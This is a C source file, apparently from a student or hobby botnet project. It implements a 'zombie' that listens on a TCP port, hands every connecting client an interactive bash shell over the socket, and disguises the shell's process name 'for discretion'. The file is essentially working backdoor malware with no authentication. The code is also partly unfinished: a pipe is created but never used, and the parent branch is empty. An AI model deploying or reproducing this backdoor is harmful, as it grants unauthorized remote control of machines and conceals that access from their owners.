/*
 * zombie.c
 * Server-side bot (zombie) that listens for controller connections 
 * and executes bash commands in an interactive shell.
 */

#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <signal.h>
#include <errno.h>
#include <stdbool.h>

#include "./config_zombie.h"
#include "../libs/socket/socket.h"
#include "../libs/socket/socket_config.h"
#include "../libs/utils/utils.h"


/// Function prototypes
void handle_client(void *client_fd_ptr);
void handle_sigchld(int signum);

/// Global variable
volatile sig_atomic_t sigchld_received = 0;

/// MAIN PROGRAM
/// Listens on a TCP port and forks child processes for each connection.
int main (int argc, char **argv) {
  int port = DEFAULT_PORT;

  if (argc == 2) {
    port = atoi(argv[1]);
  } else if (argc != 1) {
    fprintf(stderr, "Usage: %s [<PORT>]\n", argv[0]);
    return EXIT_FAILURE;
  }

  if (DEBUG) printf("[zombie] >> [%d] starts on port %d\n", getpid(), port);

  // Register the signal handler for SIGCHLD to prevent defunct processes
  ssigaction(SIGCHLD, handle_sigchld);

  // Server socket initialization
  int server_fd = initSocketServer(port);

  if (DEBUG) printf("[zombie] >> [%d] listening on port %d\n", getpid(), port);

  // Main loop to accept and handle incoming connections
  while (true) {
    int client_fd = accept(server_fd, NULL, NULL);
    if (client_fd == -1) {
      checkCond(errno != EINTR || !sigchld_received, "accept failure");
      sigchld_received = 0;
      continue;
    } 
    if (DEBUG) printf("[zombie] >> [%d] accepted new connection\n", getpid());
    fork_and_run1(handle_client, &client_fd);
    sclose(client_fd);
  }
}

/// CHILD FUNCTION

/**
 * Handles a single client connection by spawning an interactive shell.
 * 
 * PRE: client_fd_ptr: pointer to the client socket file descriptor.
 * POST: Standard streams are redirected to the socket, and bash is executed.
 */
void handle_client (void *client_fd_ptr) {
  int client_fd = *((int *)client_fd_ptr);

  int pipe[2];
  spipe(pipe);

  int Child = sfork();

  if(Child == 0){
    // FILS
    sclose(pipe[1]);

      // Redirect stdout, stderr and stdin to the socket
  sdup2(client_fd, STDOUT_FILENO);
  sdup2(client_fd, STDERR_FILENO);
  sdup2(client_fd, STDIN_FILENO);

  // Close the original descriptor after duplication
  sclose(client_fd);

  // Execute the shell
  // The process name is obscured for discretion 
  // (argv[0] = SHELL_NAME in command line)
  sexecl(SHELL_PATH, SHELL_NAME, NULL);

  } else {

    
  }
}

/// SIGNAL HANDLER

/**
 * Signal handler for SIGCHLD to clean up the terminated child process.
 *
 * PRE: signum: signal number (expected to be SIGCHLD).
 * POST: The parent reaps the terminated child process (in response to SIGCHLD)
 *       to prevent it from remaining in a zombie state.
 */
void handle_sigchld (int signum) {
  // Limitation: reaps one child at a time - may leave defunct processes
  // if multiple children exit simultaneously (SIGCHLD bit set to 1
  // may represent multiple child terminations).
  swaitpid(-1, NULL, 0);
  sigchld_received = 1;
}
